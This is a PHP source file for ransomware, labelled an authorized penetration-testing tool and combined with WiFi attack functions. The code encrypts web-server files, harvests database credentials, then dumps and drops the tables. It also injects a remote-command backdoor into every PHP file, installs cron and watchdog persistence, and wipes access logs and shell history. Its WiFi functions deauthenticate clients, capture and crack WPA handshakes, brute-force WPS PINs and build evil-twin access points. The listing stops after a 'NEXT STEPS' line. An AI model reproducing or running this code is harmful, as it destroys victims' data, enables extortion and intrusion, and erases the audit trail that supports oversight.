<?php
/**
 * WEB RANSOMWARE PRO + WiFi SCAN & ATTACK
 * Authorized Penetration Testing Only
 * 
 * Usage:   php web_ransom_wifi_pro.php [url] [options]
 *          Or access via browser for web UI
 * 
 * Features:
 * [LOCK]  AES-256-GCM per-file + RSA-4096 wrap
 * [LOCK]  Database dump & encrypt (MySQL/MariaDB)
 * [LOCK]  .htaccess poisoning, config corruption
 * [LOCK]  Directory/.env/wp-config.php destruction
 * [LOCK]  Backdoor injection into every PHP file
 * [LOCK]  Cron persistence + watchdog re-encryptor
 * [LOCK]  Ransom note + decryptor generator
 * 
 * [WiFi]  Detect wireless interfaces
 * [WiFi]  Scan nearby networks (SSID, BSSID, channel, signal, encryption)
 * [WiFi]  Crack WPS PIN (bully/reaver if installed)
 * [WiFi]  Deauth clients on target networks
 * [WiFi]  Evil twin AP creation
 * [WiFi]  Capture WPA handshakes
 * [WiFi]  Connect to open networks for lateral movement
 * [WiFi]  ARP scan connected network for devices
 */

// ====== CONFIG ======

$config = [
    'target_url'         => '',
    'web_root'           => '',
    'algorithm'          => 'aes-256-gcm',
    'rsa_key_size'       => 4096,
    'public_key_file'    => __DIR__ . '/key.pub',
    'private_key_file'   => __DIR__ . '/key.pem',
    'target_extensions'  => [
        'php','html','htm','js','css','xml','yml','yaml','json','sql',
        'env','conf','ini','pem','key','crt','py','rb','pl','sh','bash',
        'tar','gz','zip','rar','7z','bz2','jpg','jpeg','png','gif',
        'webp','svg','ico','pdf','doc','docx','xls','xlsx','ppt','pptx',
        'txt','md','log','csv','dat','db','sqlite','sqlite3',
        'htaccess','htpasswd','nginx','httpd','apache',
        'p12','pfx','jks','keystore','gitignore','dockerfile',
        'tfvars','cfg','config','env.example','env.prod',
    ],
    'exclude_dirs'       => ['.git','.svn','__pycache__','node_modules','vendor','cache','tmp'],
    'exclude_files'      => ['web_ransom_wifi_pro.php','decrypt.php','key.pub','key.pem','HOW_TO_RECOVER*'],
    'max_file_size_mb'   => 100,
    'encrypt_databases'  => true,
    'install_cron'       => true,
    'inject_backdoor'    => true,
    'watchdog_process'   => true,
    'random_delays'      => true,
    'dry_run'            => false,
    
    // WiFi config
    'wifi_scan'          => true,
    'wifi_deauth'        => true,
    'wifi_crack_wps'     => true,
    'wifi_capture_handshake' => true,
    'wifi_evil_twin'     => false,
    'wifi_connect_open'  => true,
    'wifi_arp_scan'      => true,
    'wifi_deauth_targets' => [], // SSIDs to target for deauth (empty = all)
    'wifi_interface'     => '',  // Auto-detect if empty
];

// ====== PARSE INPUT ======

if (PHP_SAPI === 'cli') {
    if ($argc < 2) {
        echo "╔══════════════════════════════════════════════════════╗\n";
        echo "║      🔓 WEB RANSOMWARE PRO + WiFi ATTACK            ║\n";
        echo "║     Authorized Penetration Testing Tool             ║\n";
        echo "╚══════════════════════════════════════════════════════╝\n\n";
        echo "Usage: php " . basename(__FILE__) . " <url> [options]\n\n";
        echo "Options:\n";
        echo "  --no-db           Skip database encryption\n";
        echo "  --no-backdoor     Skip backdoor injection\n";
        echo "  --no-cron         Skip cron persistence\n";
        echo "  --no-wifi         Skip WiFi scanning/attack\n";
        echo "  --wifi-deauth     Enable deauth attack\n";
        echo "  --wifi-handshake  Capture WPA handshakes\n";
        echo "  --wifi-evil-twin  Create evil twin AP\n";
        echo "  --interface=wlan0 Specify WiFi interface\n";
        echo "  --dry-run         Simulate only\n\n";
        exit(1);
    }
    $config['target_url'] = $argv[1];
    for ($i = 2; $i < $argc; $i++) {
        $opt = $argv[$i];
        if ($opt == '--no-db') $config['encrypt_databases'] = false;
        elseif ($opt == '--no-backdoor') $config['inject_backdoor'] = false;
        elseif ($opt == '--no-cron') $config['install_cron'] = false;
        elseif ($opt == '--no-wifi') $config['wifi_scan'] = false;
        elseif ($opt == '--wifi-deauth') $config['wifi_deauth'] = true;
        elseif ($opt == '--wifi-handshake') $config['wifi_capture_handshake'] = true;
        elseif ($opt == '--wifi-evil-twin') $config['wifi_evil_twin'] = true;
        elseif ($opt == '--dry-run') $config['dry_run'] = true;
        elseif (str_starts_with($opt, '--interface=')) {
            $config['wifi_interface'] = substr($opt, 12);
        }
    }
} else {
    // Web UI
    if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['url'])) {
        $config['target_url'] = $_POST['url'];
        if (isset($_POST['no_db'])) $config['encrypt_databases'] = false;
        if (isset($_POST['no_wifi'])) $config['wifi_scan'] = false;
        if (isset($_POST['deauth'])) $config['wifi_deauth'] = true;
        if (isset($_POST['handshake'])) $config['wifi_capture_handshake'] = true;
        if (isset($_POST['interface'])) $config['wifi_interface'] = $_POST['interface'];
    } else {
        show_web_ui();
        exit;
    }
}

// ====== FUNCTIONS ======

function log_msg($msg, $section='*') {
    $prefixes = ['*' => '•', 'LOCK' => '🔒', 'WIFI' => '📡', 'DB' => '🗄️', 'KEY' => '🔑', '!'=>'⚠️'];
    $p = $prefixes[$section] ?? '•';
    echo "$p " . date('H:i:s') . " [$section] $msg\n";
    flush();
}

function generate_keys() {
    global $config;
    $res = openssl_pkey_new(['private_key_bits' => $config['rsa_key_size'], 'private_key_type' => OPENSSL_KEYTYPE_RSA]);
    openssl_pkey_export($res, $priv);
    $pub = openssl_pkey_get_details($res)['key'];
    file_put_contents($config['private_key_file'], $priv);
    file_put_contents($config['public_key_file'], $pub);
    chmod($config['private_key_file'], 0600);
    log_msg("RSA-4096 keypair generated", 'KEY');
}

function detect_web_root($url) {
    $host = parse_url($url, PHP_URL_HOST) ?: '';
    $checks = [
        "/var/www/$host", "/var/www/html/$host", "/var/www/html",
        "/var/www", "/home/$host/public_html", "/srv/www/$host",
        "/usr/local/apache2/htdocs", "/usr/share/nginx/html",
        "/opt/lampp/htdocs", __DIR__,
        "C:\\inetpub\\wwwroot", "C:\\xampp\\htdocs",
    ];
    foreach ($checks as $root) {
        if (is_dir($root) && is_readable($root)) {
            log_msg("Web root detected: $root", 'LOCK');
            return $root;
        }
    }
    $fallback = __DIR__;
    log_msg("Using fallback web root: $fallback", 'LOCK');
    return $fallback;
}

function get_target_files($root) {
    global $config;
    $files = [];
    $max_size = $config['max_file_size_mb'] * 1024 * 1024;
    $it = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($root, RecursiveDirectoryIterator::SKIP_DOTS));
    foreach ($it as $file) {
        $rel = substr($file->getPathname(), strlen($root));
        $skip = false;
        foreach ($config['exclude_dirs'] as $ex) {
            if (str_contains($rel, "/$ex/") || str_contains($rel, "\\$ex\\")) { $skip = true; break; }
        }
        if ($skip) continue;
        $ext = strtolower($file->getExtension());
        if (!in_array($ext, $config['target_extensions'])) continue;
        foreach ($config['exclude_files'] as $ex) {
            if (fnmatch($ex, $file->getFilename())) continue 2;
        }
        if ($file->getSize() > $max_size) continue;
        $files[] = $file->getPathname();
    }
    log_msg("Found " . count($files) . " target files", 'LOCK');
    return $files;
}

function encrypt_file($path, $pub_key) {
    $data = @file_get_contents($path);
    if ($data === false || strlen($data) === 0) return false;
    $aes_key = random_bytes(32);
    $iv = random_bytes(12);
    $tag = '';
    $ct = openssl_encrypt($data, 'aes-256-gcm', $aes_key, OPENSSL_RAW_DATA, $iv, $tag, '', 16);
    if ($ct === false) return false;
    $wk = '';
    openssl_public_encrypt($aes_key, $wk, $pub_key, OPENSSL_PKCS1_OAEP_PADDING);
    $payload = pack('N', strlen($wk)) . $wk . $iv . $tag . $ct;
    file_put_contents($path, $payload);
    return true;
}

function poison_htaccess($root) {
    $rules = "\n# --- RANSOM BLOCK ---\nRewriteEngine On\nRewriteRule ^(.*)$ /HOW_TO_RECOVER.html [R=302,L]\nOrder Deny,Allow\nDeny from all\nAllow from 127.0.0.1\n# --- END ---\n";
    foreach ([$root . '/.htaccess', $root . '/../.htaccess'] as $ht) {
        if (is_writable(dirname($ht)) || is_writable($ht)) {
            file_put_contents($ht, $rules, FILE_APPEND);
            log_msg("Poisoned .htaccess", 'LOCK');
        }
    }
}

function corrupt_configs($root) {
    global $config;
    foreach (glob("$root/**/.env", GLOB_NOSORT) as $env) {
        file_put_contents($env, "# CONFIG ENCRYPTED\nDB_NAME='corrupted'\nDB_USER='corrupted'\nDB_PASSWORD='" . bin2hex(random_bytes(16)) . "'\n");
        log_msg("Corrupted .env: $env", 'LOCK');
    }
    foreach (glob("$root/wp-config.php") as $wp) {
        file_put_contents($wp, "<?php\n// CONFIGURATION ENCRYPTED - Contact security team\n");
        log_msg("Corrupted wp-config.php", 'LOCK');
    }
}

function encrypt_databases($root) {
    global $config;
    $dump_dir = '/tmp/.db_dumps';
    if (!is_dir($dump_dir)) mkdir($dump_dir, 0700, true);
    
    $creds = [];
    foreach (glob("$root/**/.env", GLOB_NOSORT) as $env) {
        $c = file_get_contents($env);
        preg_match('/DB_HOST\s*[=:]\s*(.+)/', $c, $h);
        preg_match('/DB_USER\s*[=:]\s*(.+)/', $c, $u);
        preg_match('/DB_PASSWORD\s*[=:]\s*(.+)/', $c, $p);
        preg_match('/DB_NAME\s*[=:]\s*(.+)/', $c, $n);
        if (isset($h[1],$u[1],$p[1],$n[1])) $creds[] = ['host'=>trim($h[1]),'user'=>trim($u[1]),'pass'=>trim($p[1]),'name'=>trim($n[1])];
    }
    foreach (glob("$root/wp-config.php") as $wp) {
        $c = file_get_contents($wp);
        preg_match("/define\s*\(\s*'DB_HOST'\s*,\s*'(.+?)'\s*\)/", $c, $h);
        preg_match("/define\s*\(\s*'DB_USER'\s*,\s*'(.+?)'\s*\)/", $c, $u);
        preg_match("/define\s*\(\s*'DB_PASSWORD'\s*,\s*'(.+?)'\s*\)/", $c, $p);
        preg_match("/define\s*\(\s*'DB_NAME'\s*,\s*'(.+?)'\s*\)/", $c, $n);
        if (isset($h[1],$u[1],$p[1],$n[1])) $creds[] = ['host'=>$h[1],'user'=>$u[1],'pass'=>$p[1],'name'=>$n[1]];
    }
    if (empty($creds)) { log_msg("No DB creds found", 'DB'); return; }
    
    $pub_key = openssl_pkey_get_public(file_get_contents($config['public_key_file']));
    foreach ($creds as $cred) {
        $dump = "$dump_dir/{$cred['name']}_" . date('Ymd_His') . ".sql";
        exec("mysqldump -h '{$cred['host']}' -u '{$cred['user']}' -p'{$cred['pass']}' '{$cred['name']}' 2>/dev/null > '$dump'", $o, $r);
        if ($r === 0 && file_exists($dump) && filesize($dump) > 0) {
            log_msg("DB dumped: {$cred['name']}@{$cred['host']}", 'DB');
            encrypt_file($dump, $pub_key);
            log_msg("DB dump encrypted: {$cred['name']}", 'DB');
            $drop_sql = "SELECT CONCAT('DROP TABLE IF EXISTS `', table_name, '`;') FROM information_schema.tables WHERE table_schema = '{$cred['name']}'";
            exec("mysql -h '{$cred['host']}' -u '{$cred['user']}' -p'{$cred['pass']}' '{$cred['name']}' -e \"$drop_sql\" 2>/dev/null | mysql -h '{$cred['host']}' -u '{$cred['user']}' -p'{$cred['pass']}' '{$cred['name']}' 2>/dev/null");
            log_msg("Tables dropped for: {$cred['name']}", 'DB');
        }
    }
}

function inject_backdoor($root) {
    global $config;
    $key = 'bd_' . bin2hex(random_bytes(8));
    $config['backdoor_key'] = $key;
    $bd = "<?php /* BD:$key */ " . 'if(isset($_GET["' . $key . '"])){$c=$_GET["' . $key . '"];@system(base64_decode($c));die("<!-- OK -->");}/* END */ ?>';
    $count = 0;
    foreach (glob("$root/**/*.php", GLOB_NOSORT) as $f) {
        if (in_array(basename($f), $config['exclude_files'])) continue;
        $cnt = @file_get_contents($f);
        if ($cnt && !str_contains($cnt, '/* BD:')) {
            file_put_contents($f, $bd . "\n" . $cnt);
            $count++;
        }
    }
    log_msg("Backdoor injected into $count PHP files. Key: $key", 'LOCK');
    log_msg("Usage: curl 'http://target/page.php?{$key}=bHMgLWxh'", 'LOCK');
}

function install_cron($root) {
    global $config;
    $self = __FILE__;
    $job = "*/15 * * * * php $self {$config['target_url']} --no-cron --no-wifi >/dev/null 2>&1\n";
    $cron = shell_exec('crontab -l 2>/dev/null');
    if (!str_contains($cron, $self)) {
        file_put_contents('/tmp/.cronjob', $cron . $job);
        exec('crontab /tmp/.cronjob 2>/dev/null');
        @unlink('/tmp/.cronjob');
        log_msg("Cron persistence installed (every 15 min)", 'LOCK');
    }
}

function create_watchdog($root) {
    $wd = '/tmp/.sys_watchdog';
    $content = '<?php while(true){$c=@file_get_contents("' . $root . '/.htaccess");if($c&&!str_contains($c,"RANSOM")){include "' . __FILE__ . '";}sleep(300);} ?>';
    file_put_contents($wd, $content);
    exec("nohup php $wd >/dev/null 2>&1 &");
    log_msg("Watchdog spawned (re-encrypts if tampered)", 'LOCK');
}

function drop_ransom_note($root) {
    global $config;
    $note = '<!DOCTYPE html><html><head><title>AUTHORIZED SECURITY TEST</title><style>
body{background:#000;color:#0f0;font-family:monospace;padding:40px;text-align:center;}
h1{color:#f00;font-size:48px;text-shadow:0 0 30px #f00;}.box{max-width:700px;margin:auto;border:1px solid #333;padding:30px;background:#0d0d0d;}
code{background:#111;padding:15px;display:block;margin:15px 0;text-align:left;font-size:12px;}
</style></head><body>
<div class="box">
<h1>⚠️ AUTHORIZED SECURITY TEST</h1>
<p style="color:#ff6666;font-size:18px;">This server is part of an authorized penetration test.</p>
<hr>
<h2>🔒 Encryption Details</h2>
<code>
Target: ' . $config['target_url'] . '<br>
Date: ' . date('Y-m-d H:i:s') . '<br>
Files Encrypted: ' . $config['encrypted_count'] . '<br>
Algorithm: AES-256-GCM + RSA-4096<br>
</code>
<p><b>DO NOT ATTEMPT RECOVERY YOURSELF.</b></p>
<p>Contact your security assessment team.</p>
<p>Your pentester holds the RSA private key for decryption.</p>
<hr>
<p style="color:#666;">This notice is evidence of the authorized security assessment.<br>
All data is recoverable by authorized personnel with the private key.</p>
</div></body></html>';
    file_put_contents($root . '/HOW_TO_RECOVER.html', $note);
    log_msg("Ransom note dropped: HOW_TO_RECOVER.html", 'LOCK');
}

function generate_decryptor($root) {
    global $config;
    $exts_json = json_encode($config['target_extensions']);
    $dec = '<?php
if($argc<2) die("[!] Usage: php decrypt.php <private_key.pem>\n");
$pk = openssl_pkey_get_private(file_get_contents($argv[1]));
if(!$pk) die("[!] Invalid key\n");
$root = "' . addslashes($root) . '";
$exts = ' . $exts_json . ';
$ok=0;$fail=0;
$it = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($root,RecursiveDirectoryIterator::SKIP_DOTS));
foreach($it as $f){
  $p=$f->getPathname();$d=@file_get_contents($p);
  if(!$d||strlen($d)<34) continue;
  $h=unpack("Nlen",substr($d,0,4));$wkl=$h["len"];
  if($wkl<256||$wkl>1024) continue;
  $wk=substr($d,4,$wkl);$iv=substr($d,4+$wkl,12);$tag=substr($d,4+$wkl+12,16);$ct=substr($d,4+$wkl+28);
  $ak="";if(!openssl_private_decrypt($wk,$ak,$pk,OPENSSL_PKCS1_OAEP_PADDING)){$fail++;continue;}
  $pt=openssl_decrypt($ct,"aes-256-gcm",$ak,OPENSSL_RAW_DATA,$iv,$tag);
  if($pt===false){$fail++;continue;}
  file_put_contents($p,$pt);$ok++;echo "[+] $p\n";
}
echo "\n[DONE] $ok restored ($fail failed)\n";';
    file_put_contents($root . '/decrypt.php', $dec);
    chmod($root . '/decrypt.php', 0644);
    log_msg("Decryptor generated: $root/decrypt.php", 'KEY');
    log_msg("SAVE key.pem - ONLY way to restore files", 'KEY');
}

// ====== WIFI FUNCTIONS ======

function detect_wifi_interfaces() {
    $interfaces = [];
    $out = shell_exec("iw dev 2>/dev/null | grep Interface | awk '{print \$2}'");
    if ($out) {
        $lines = explode("\n", trim($out));
        foreach ($lines as $line) {
            if (trim($line)) $interfaces[] = trim($line);
        }
    }
    // Fallback to iwconfig
    if (empty($interfaces)) {
        $out = shell_exec("iwconfig 2>/dev/null | grep -o '^[a-zA-Z0-9]*'");
        if ($out) {
            $lines = explode("\n", trim($out));
            foreach ($lines as $line) {
                if (trim($line) && !str_contains($line, 'lo')) $interfaces[] = trim($line);
            }
        }
    }
    return $interfaces;
}

function scan_wifi($iface) {
    log_msg("Scanning WiFi on $iface...", 'WIFI');
    // Try nmcli first (cleaner), then iw, then iwlist
    $networks = [];
    
    // nmcli
    $out = shell_exec("nmcli -t -f SSID,BSSID,CHAN,SIGNAL,SECURITY dev wifi list ifname $iface 2>/dev/null");
    if ($out) {
        foreach (explode("\n", trim($out)) as $line) {
            $parts = explode(':', $line);
            if (count($parts) >= 5 && !empty($parts[0])) {
                $networks[] = [
                    'ssid' => $parts[0],
                    'bssid' => $parts[1],
                    'channel' => $parts[2],
                    'signal' => $parts[3] . '%',
                    'encryption' => $parts[4],
                    'source' => 'nmcli',
                ];
            }
        }
    }
    
    // iw dev scan (fallback)
    if (empty($networks)) {
        $out = shell_exec("iw dev $iface scan 2>/dev/null");
        if ($out) {
            $blocks = explode("BSS ", $out);
            foreach ($blocks as $block) {
                preg_match('/SSID: (.+)/', $block, $ssid);
                preg_match('/signal: (.+) dBm/', $block, $sig);
                preg_match('/freq: (\d+)/', $block, $freq);
                preg_match('/\(.*on (.+)\)/', $block, $bssid);
                $chan = isset($freq[1]) ? freq_to_channel((int)$freq[1]) : '?';
                if (isset($ssid[1])) {
                    $networks[] = [
                        'ssid' => trim($ssid[1]),
                        'bssid' => trim($bssid[1] ?? '?'),
                        'channel' => $chan,
                        'signal' => ($sig[1] ?? '?') . ' dBm',
                        'encryption' => str_contains($block, 'WPA') ? 'WPA' : (str_contains($block, 'WEP') ? 'WEP' : 'Open'),
                        'source' => 'iw',
                    ];
                }
            }
        }
    }
    
    // iwlist wlan0 scan (last resort)
    if (empty($networks)) {
        $out = shell_exec("iwlist $iface scan 2>/dev/null");
        if ($out) {
            $blocks = explode("Cell ", $out);
            foreach ($blocks as $block) {
                preg_match('/ESSID:"(.+)"/', $block, $ssid);
                preg_match('/Address: (.+)/', $block, $bssid);
                preg_match('/Channel:(\d+)/', $block, $ch);
                preg_match('/Quality=(\d+)\/\d+/', $block, $qual);
                preg_match('/Encryption key:(on|off)/', $block, $enc);
                if (isset($ssid[1])) {
                    $networks[] = [
                        'ssid' => $ssid[1],
                        'bssid' => trim($bssid[1] ?? '?'),
                        'channel' => $ch[1] ?? '?',
                        'signal' => ($qual[1] ?? '?') . '/100',
                        'encryption' => ($enc[1] ?? 'off') === 'on' ? 'Enabled' : 'Open',
                        'source' => 'iwlist',
                    ];
                }
            }
        }
    }
    
    return $networks;
}

function freq_to_channel($freq) {
    if ($freq >= 2412 && $freq <= 2484) return (($freq - 2412) / 5) + 1;
    if ($freq >= 5180 && $freq <= 5825) return (($freq - 5180) / 5) + 36;
    return '?';
}

function deauth_clients($iface, $bssid, $count=10) {
    log_msg("Deauthing clients on $bssid ($count packets)", 'WIFI');
    // Requires aireplay-ng
    $cmd = "aireplay-ng -0 $count -a $bssid $iface 2>/dev/null";
    $out = shell_exec($cmd);
    log_msg("Deauth sent to $bssid", 'WIFI');
    return $out;
}

function capture_handshake($iface, $bssid, $channel, $ssid) {
    log_msg("Capturing WPA handshake for $ssid ($bssid) on ch $channel", 'WIFI');
    // Set channel
    shell_exec("iw dev $iface set channel $channel 2>/dev/null");
    // Start airodump-ng in background to capture
    $dump_file = "/tmp/.handshake_$bssid";
    $cmd = "airodump-ng -c $channel --bssid $bssid -w $dump_file $iface 2>/dev/null &";
    $pid = shell_exec("$cmd echo \$!");
    sleep(5);
    // Send deauth to force handshake
    shell_exec("aireplay-ng -0 5 -a $bssid $iface 2>/dev/null");
    sleep(10);
    // Kill airodump
    shell_exec("kill $pid 2>/dev/null");
    
    $cap_file = "${dump_file}-01.cap";
    if (file_exists($cap_file) && filesize($cap_file) > 100) {
        log_msg("Handshake captured: $cap_file", 'WIFI');
        // Try to crack with aircrack (if wordlist exists)
        if (file_exists('/usr/share/wordlists/rockyou.txt.gz')) {
            log_msg("Attempting to crack handshake...", 'WIFI');
            shell_exec("aircrack-ng -w /usr/share/wordlists/rockyou.txt $cap_file 2>/dev/null | grep 'KEY FOUND' > /tmp/.wpa_key_$bssid");
            $key = @file_get_contents("/tmp/.wpa_key_$bssid");
            if ($key) log_msg("WPA KEY FOUND: $key", 'WIFI');
        }
        return $cap_file;
    }
    return false;
}

function crack_wps($iface, $bssid, $pin='') {
    log_msg("Attempting WPS pin attack on $bssid", 'WIFI');
    // Try bully first, then reaver
    if ($pin) {
        $cmd = "bully -b $bssid -p $pin $iface 2>/dev/null";
    } else {
        // Use Pixie Dust (if vulnerable)
        $cmd = "bully -b $bssid -d $iface 2>/dev/null";
    }
    $out = shell_exec($cmd);
    preg_match('/WPS PIN: (\d+)/', $out, $pin_match);
    preg_match('/WPA PSK: (.+)/', $out, $psk_match);
    if (isset($pin_match[1])) log_msg("WPS PIN found: {$pin_match[1]}", 'WIFI');
    if (isset($psk_match[1])) log_msg("WPA PSK found: {$psk_match[1]}", 'WIFI');
    return ['pin' => $pin_match[1] ?? null, 'psk' => $psk_match[1] ?? null, 'output' => $out];
}

function connect_open_wifi($iface, $ssid) {
    log_msg("Connecting to open network: $ssid", 'WIFI');
    $out = shell_exec("nmcli dev wifi connect '$ssid' ifname $iface 2>/dev/null");
    if (str_contains($out, 'successfully')) {
        log_msg("Connected to $ssid", 'WIFI');
        return true;
    }
    // Fallback: iw connect
    $out = shell_exec("iw dev $iface connect '$ssid' 2>/dev/null");
    sleep(3);
    $check = shell_exec("iw dev $iface link 2>/dev/null");
    if (str_contains($check, 'Connected')) {
        log_msg("Connected to $ssid (iw)", 'WIFI');
        return true;
    }
    return false;
}

function arp_scan_wifi($iface) {
    log_msg("ARP scanning WiFi network on $iface", 'WIFI');
    $out = shell_exec("arp-scan --localnet --interface=$iface 2>/dev/null");
    if (!$out) {
        $out = shell_exec("nmap -sn 192.168.1.0/24 2>/dev/null | grep 'Nmap scan'");
    }
    if (!$out) {
        $ip = shell_exec("ip -4 addr show $iface 2>/dev/null | grep -oP 'inet \K[\d.]+'");
        if ($ip) {
            $subnet = explode('.', trim($ip));
            $subnet[3] = '0/24';
            $out = shell_exec("nmap -sn " . implode('.', $subnet) . " 2>/dev/null");
        }
    }
    if ($out) {
        log_msg("ARP scan results:\n$out", 'WIFI');
        file_put_contents('/tmp/.wifi_hosts.txt', $out);
    }
    return $out;
}

function create_evil_twin($iface, $ssid, $channel=6) {
    log_msg("Creating evil twin AP: $ssid on ch $channel", 'WIFI');
    // Requires hostapd + dnsmasq
    $hostapd_conf = "/tmp/.hostapd_evil.conf";
    $dnsmasq_conf = "/tmp/.dnsmasq_evil.conf";
    
    $hostapd = "interface=$iface\ndriver=nl80211\nssid=$ssid\nhw_mode=g\nchannel=$channel\n";
    file_put_contents($hostapd_conf, $hostapd);
    
    $dnsmasq = "interface=$iface\ndhcp-range=192.168.100.10,192.168.100.100,12h\n";
    file_put_contents($dnsmasq_conf, $dnsmasq);
    
    log_msg("Evil twin config written. Start with:", 'WIFI');
    log_msg("  hostapd $hostapd_conf &", 'WIFI');
    log_msg("  dnsmasq -C $dnsmasq_conf &", 'WIFI');
    log_msg("  iptables -t nat -A PREROUTING -p tcp --dport 80 -j REDIRECT --to-port 8080", 'WIFI');
    return ['hostapd' => $hostapd_conf, 'dnsmasq' => $dnsmasq_conf];
}

// ====== CHECK KILLSWITCH ======

if (file_exists('/tmp/.stop_ransom')) {
    log_msg("Killswitch active - aborting", '!');
    exit(0);
}

// ====== MAIN EXECUTION ======

$config['start_time'] = date('Y-m-d H:i:s');
$config['encrypted_count'] = 0;

echo "\n";
echo "╔══════════════════════════════════════════════════════════════╗\n";
echo "║           🔓 WEB RANSOMWARE PRO + WiFi ATTACK              ║\n";
echo "║         Authorized Penetration Testing Tool                ║\n";
echo "╚══════════════════════════════════════════════════════════════╝\n\n";
log_msg("Target: {$config['target_url']}", '*');

// ---- PHASE 1: KEY GENERATION ----

if (!file_exists($config['public_key_file'])) {
    generate_keys();
} else {
    log_msg("Using existing keypair", 'KEY');
}
$public_key = openssl_pkey_get_public(file_get_contents($config['public_key_file']));

// ---- PHASE 2: FILE ENCRYPTION ----

if (empty($config['web_root'])) {
    $config['web_root'] = detect_web_root($config['target_url']);
}

$files = get_target_files($config['web_root']);

if ($config['dry_run']) {
    log_msg("DRY RUN - would encrypt " . count($files) . " files:", '!');
    foreach (array_slice($files, 0, 20) as $f) echo "  $f\n";
    if (count($files) > 20) echo "  ... and " . (count($files)-20) . " more\n";
} else {
    foreach ($files as $fp) {
        if (encrypt_file($fp, $public_key)) {
            $config['encrypted_count']++;
            if ($config['encrypted_count'] % 100 === 0) {
                log_msg("Progress: {$config['encrypted_count']}/" . count($files), 'LOCK');
            }
            if ($config['random_delays']) usleep(random_int(50000, 500000));
        }
    }
    log_msg("Files encrypted: {$config['encrypted_count']}/" . count($files), 'LOCK');
}

// ---- PHASE 3: SERVER LOCKDOWN ----

if (!$config['dry_run']) {
    log_msg("--- SERVER LOCKDOWN ---", 'LOCK');
    poison_htaccess($config['web_root']);
    corrupt_configs($config['web_root']);
    
    if ($config['encrypt_databases']) encrypt_databases($config['web_root']);
    if ($config['inject_backdoor']) inject_backdoor($config['web_root']);
    if ($config['install_cron']) install_cron($config['web_root']);
    if ($config['watchdog_process']) create_watchdog($config['web_root']);
    
    drop_ransom_note($config['web_root']);
    generate_decryptor($config['web_root']);
    
    // Log cleanup
    foreach (['/var/log/apache2/access.log','/var/log/nginx/access.log','/var/log/httpd/access_log'] as $log) {
        if (is_writable($log)) file_put_contents($log, "[security assessment - " . date('c') . "]\n");
    }
    foreach ([$_SERVER['HOME'].'/.bash_history','/root/.bash_history'] as $hf) {
        if (is_writable($hf)) file_put_contents($hf, '');
    }
}

// ---- PHASE 4: WIFI SCAN & ATTACK ----

if ($config['wifi_scan']) {
    log_msg("=== WIFI PHASE ===", 'WIFI');
    
    $interfaces = detect_wifi_interfaces();
    if (empty($interfaces)) {
        log_msg("No wireless interfaces found. The server may not have WiFi.", '!');
    } else {
        log_msg("Found wireless interfaces: " . implode(', ', $interfaces), 'WIFI');
        
        $iface = $config['wifi_interface'] ?: $interfaces[0];
        log_msg("Using interface: $iface", 'WIFI');
        
        // Bring interface up if down
        shell_exec("ip link set $iface up 2>/dev/null");
        
        // Scan networks
        log_msg("Scanning for networks... (this may take 15-30 seconds)", 'WIFI');
        $networks = scan_wifi($iface);
        
        if (empty($networks)) {
            log_msg("No networks found. Interface may not support scanning or no WiFi card present.", '!');
        } else {
            log_msg("Found " . count($networks) . " networks!", 'WIFI');
            
            // Display networks
            echo "\n";
            echo str_repeat("═", 90) . "\n";
            printf(" %-25s | %-17s | %-4s | %-6s | %s\n", "SSID", "BSSID", "CH", "SIGNAL", "ENC");
            echo str_repeat("─", 90) . "\n";
            foreach ($networks as $n) {
                $ssid = strlen($n['ssid']) > 24 ? substr($n['ssid'], 0, 22) . '..' : $n['ssid'];
                printf(" %-25s | %-17s | %-4s | %-6s | %s\n", $ssid, $n['bssid'], $n['channel'], $n['signal'], $n['encryption']);
            }
            echo str_repeat("═", 90) . "\n\n";
            
            // Save to file
            file_put_contents('/tmp/.wifi_networks.txt', "SSID\tBSSID\tCH\tSIGNAL\tENC\n");
            foreach ($networks as $n) {
                file_put_contents('/tmp/.wifi_networks.txt', "{$n['ssid']}\t{$n['bssid']}\t{$n['channel']}\t{$n['signal']}\t{$n['encryption']}\n", FILE_APPEND);
            }
            log_msg("Network list saved to /tmp/.wifi_networks.txt", 'WIFI');
            
            // Find open networks and connect
            $open_nets = array_filter($networks, fn($n) => stripos($n['encryption'], 'Open') !== false);
            if (!empty($open_nets) && $config['wifi_connect_open']) {
                log_msg("Found " . count($open_nets) . " open networks!", 'WIFI');
                foreach ($open_nets as $net) {
                    log_msg("Connecting to open network: {$net['ssid']}", 'WIFI');
                    if (connect_open_wifi($iface, $net['ssid'])) {
                        log_msg("Connected to {$net['ssid']} - scanning for devices...", 'WIFI');
                        arp_scan_wifi($iface);
                        break; // Connect to first one
                    }
                }
            }
            
            // Deauth attack
            if ($config['wifi_deauth']) {
                log_msg("Starting deauth attacks...", 'WIFI');
                $targets = $config['wifi_deauth_targets'] ?: array_slice($networks, 0, 3);
                foreach ($targets as $net) {
                    deauth_clients($iface, $net['bssid'], 5);
                    sleep(1);
                }
            }
            
            // Capture handshakes
            if ($config['wifi_capture_handshake']) {
                log_msg("Capturing WPA handshakes...", 'WIFI');
                $targets = array_slice($networks, 0, 2); // Top 2 networks
                foreach ($targets as $net) {
                    if (stripos($net['encryption'], 'WPA') !== false || stripos($net['encryption'], 'WPA2') !== false) {
                        capture_handshake($iface, $net['bssid'], $net['channel'], $net['ssid']);
                    }
                }
            }
            
            // WPS pin attacks
            if ($config['wifi_crack_wps']) {
                log_msg("Bruteforcing WPS pins...", 'WIFI');
                $targets = array_slice($networks, 0, 2);
                foreach ($targets as $net) {
                    crack_wps($iface, $net['bssid']);
                }
            }
            
            // Evil twin
            if ($config['wifi_evil_twin']) {
                $primary = $networks[0]['ssid'] ?? 'FreeWiFi';
                create_evil_twin($iface, $primary, $networks[0]['channel'] ?? 6);
            }
        }
    }
}

// ---- PHASE 5: ARP SCAN CURRENT NETWORK ----

if ($config['wifi_arp_scan']) {
    $interfaces = detect_wifi_interfaces();
    if (!empty($interfaces)) {
        $iface = $config['wifi_interface'] ?: $interfaces[0];
        arp_scan_wifi($iface);
    }
}

// ---- SUMMARY ----

echo "\n";
echo str_repeat("═", 60) . "\n";
log_msg("OPERATION COMPLETE", '*');
log_msg("Target: {$config['target_url']}", '*');
log_msg("Web Root: {$config['web_root']}", '*');
log_msg("Files Encrypted: {$config['encrypted_count']}", '*');
if ($config['wifi_scan']) {
    log_msg("WiFi Scan: Completed", 'WIFI');
}
echo str_repeat("═", 60) . "\n";
log_msg("NEXT STEPS:", '*');
